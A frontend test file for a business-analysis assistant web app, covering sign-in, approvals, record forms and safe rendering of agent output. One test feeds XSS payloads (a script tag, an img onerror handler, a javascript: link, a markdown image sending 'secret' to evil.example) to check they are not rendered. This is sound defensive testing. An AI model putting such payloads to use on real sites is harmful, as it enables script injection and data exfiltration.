import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { cleanup, render, screen, waitFor } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { MemoryRouter } from "react-router-dom";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { App, SignIn } from "../App";
import { Md, ToastHost } from "../ui";

type Handler = (body: any, url: string) => [number, unknown];
let routes: Record<string, Handler>;
const calls: { method: string; url: string; body: any; headers: any }[] = [];

beforeEach(() => {
  calls.length = 0;
  HTMLDialogElement.prototype.showModal = function () { this.setAttribute("open", ""); };
  Element.prototype.scrollTo = () => {};
  vi.stubGlobal("matchMedia", () => ({ matches: false }));
  vi.stubGlobal("fetch", async (url: string, init: any = {}) => {
    const body = init.body ? JSON.parse(init.body) : undefined;
    calls.push({ method: init.method, url, body, headers: init.headers });
    const key = `${init.method} ${url.replace("/api/v1", "").split("?")[0]}`;
    const [status, data] = routes[key]?.(body, url) ?? [404, { error: { code: "not_found", message: `No stub for ${key}` } }];
    return new Response(data === undefined ? null : JSON.stringify(data), { status, headers: { "content-type": "application/json" } });
  });
});
afterEach(cleanup);

const mount = (node: React.ReactNode, path = "/") => render(
  <QueryClientProvider client={new QueryClient({ defaultOptions: { queries: { retry: false } } })}><MemoryRouter initialEntries={[path]}><ToastHost>{node}</ToastHost></MemoryRouter></QueryClientProvider>);

const me = { id: "u", name: "Lead", email: "l@example.com", role: "admin", preferences: {} };
const project = { id: "p1", name: "Clinic", client: "Northside", industry: "", description: "", business_problem: "", scope_summary: "", status: "active", token_budget: 0, role: "owner", updated_at: new Date().toISOString() };
const base: Record<string, Handler> = {
  "GET /auth/me": () => [200, me], "GET /projects": () => [200, [project]], "GET /projects/p1": () => [200, project], "GET /projects/p1/approvals": () => [200, []],
  "GET /setup-state": () => [200, { llm_ready: true }], "GET /modes": () => [200, { auto: "Auto" }], "GET /conversations": () => [200, []],
};

describe("sign in", () => {
  it("shows the server's message and sends the CSRF header", async () => {
    routes = { "GET /auth/status": () => [200, { needs_setup: false }], "POST /auth/login": () => [401, { error: { code: "unauthorized", message: "The email or password is not correct." } }] };
    const done = vi.fn();
    mount(<SignIn onDone={done} />);
    await userEvent.type(await screen.findByLabelText("Email"), "a@example.com");
    await userEvent.type(screen.getByLabelText("Password"), "secret");
    await userEvent.click(screen.getByRole("button", { name: "Sign in" }));
    expect((await screen.findByRole("alert")).textContent).toContain("not correct");
    expect(done).not.toHaveBeenCalled();
    expect(calls.at(-1)!.headers["x-bip-request"]).toBe("1");
  });
});

describe("untrusted text", () => {
  it("never renders HTML or remote images from agent output", () => {
    const { container } = mount(<Md>{"<script>alert(1)</script><img src=x onerror=alert(1)> ![t](https://evil.example/?q=secret) [x](javascript:alert(1))"}</Md>);
    expect(container.querySelector("script, img")).toBeNull();
    expect(container.querySelector("a")?.getAttribute("href") ?? "").not.toContain("javascript:");
  });
});

describe("assistant", () => {
  it("sends the message and shows platform-reported failures next to the reply", async () => {
    routes = { ...base, "POST /messages": () => [202, { run_id: "r1", conversation_id: "c1" }], "GET /conversations/c1": () => [200, { project_id: "p1", active_run: null, messages: [
      { id: "1", role: "user", content: "Write the BRD", run_id: "r1", payload: {} },
      { id: "2", role: "assistant", content: "All done!", run_id: "r1", payload: { created: [], failures: [{ task: "brd", agent: "requirements_engineering", message: "More information is needed first.", missing: ["At least one stakeholder"] }], next_questions: [] } }] }] };
    mount(<App />, "/p/p1/assistant");
    await userEvent.type(await screen.findByLabelText("Message to the Lead BA"), "Write the BRD{Enter}");
    await screen.findByText(/At least one stakeholder/);
    expect(calls.find((c) => c.url.endsWith("/messages"))!.body).toMatchObject({ content: "Write the BRD", project_id: "p1", mode: "auto" });
  });
});

describe("approvals", () => {
  const uat = { id: "a1", checkpoint: "uat_acceptance", title: "Final UAT acceptance", status: "pending", requested_by: "Lead", requested_by_kind: "user", requested_at: new Date().toISOString(), payload: { gaps: [] }, entity_id: "", comment: "", evidence: "" };
  it("requires a client representative and evidence for UAT", async () => {
    routes = { ...base, "GET /projects/p1/approvals": () => [200, [uat]], "GET /projects/p1/baselines": () => [200, { items: [], drift: null }], "POST /projects/p1/approvals/a1/decide": () => [200, {}] };
    mount(<App />, "/p/p1/approvals");
    await userEvent.click(await screen.findByRole("button", { name: "Review" }));
    await userEvent.click(screen.getByRole("button", { name: "Record acceptance" }));
    expect(calls.some((c) => c.url.includes("/decide"))).toBe(false);
    await userEvent.type(screen.getByLabelText("Client representative"), "Dana");
    await userEvent.type(screen.getByLabelText(/Evidence/), "Signed form");
    await userEvent.click(screen.getByRole("button", { name: "Record acceptance" }));
    await waitFor(() => expect(calls.find((c) => c.url.includes("/decide"))?.body).toMatchObject({ decision: "approved", on_behalf_of: "Dana", evidence: "Signed form" }));
  });
});

describe("records", () => {
  it("builds the form from the server schema", async () => {
    const entity = { label: "Requirement", plural: "Requirements", prefix: "FR", statuses: ["draft"], approvable: true, upstream: ["objective"], schema: { properties: { title: { type: "string", maxLength: 500 }, priority: { enum: ["must", "should"], type: "string", default: "should" } } } };
    routes = { ...base, "GET /meta": () => [200, { entities: { requirement: entity, business_rule: entity, objective: entity } }], "GET /projects/p1/records/requirement": () => [200, { items: [], total: 0 }], "POST /projects/p1/records/requirement": () => [201, { code: "FR-001" }] };
    mount(<App />, "/p/p1/requirements");
    await userEvent.click(await screen.findByRole("button", { name: "Add requirement" }));
    await userEvent.type(screen.getByLabelText("Title"), "Reminder");
    await userEvent.type(screen.getByLabelText(/Comes from/), "OBJ-001, BR-002");
    await userEvent.click(screen.getByRole("button", { name: "Save" }));
    await waitFor(() => expect(calls.find((c) => c.method === "POST")?.body).toEqual({ values: { title: "Reminder", priority: "should" }, derives_from: ["OBJ-001", "BR-002"] }));
  });
});
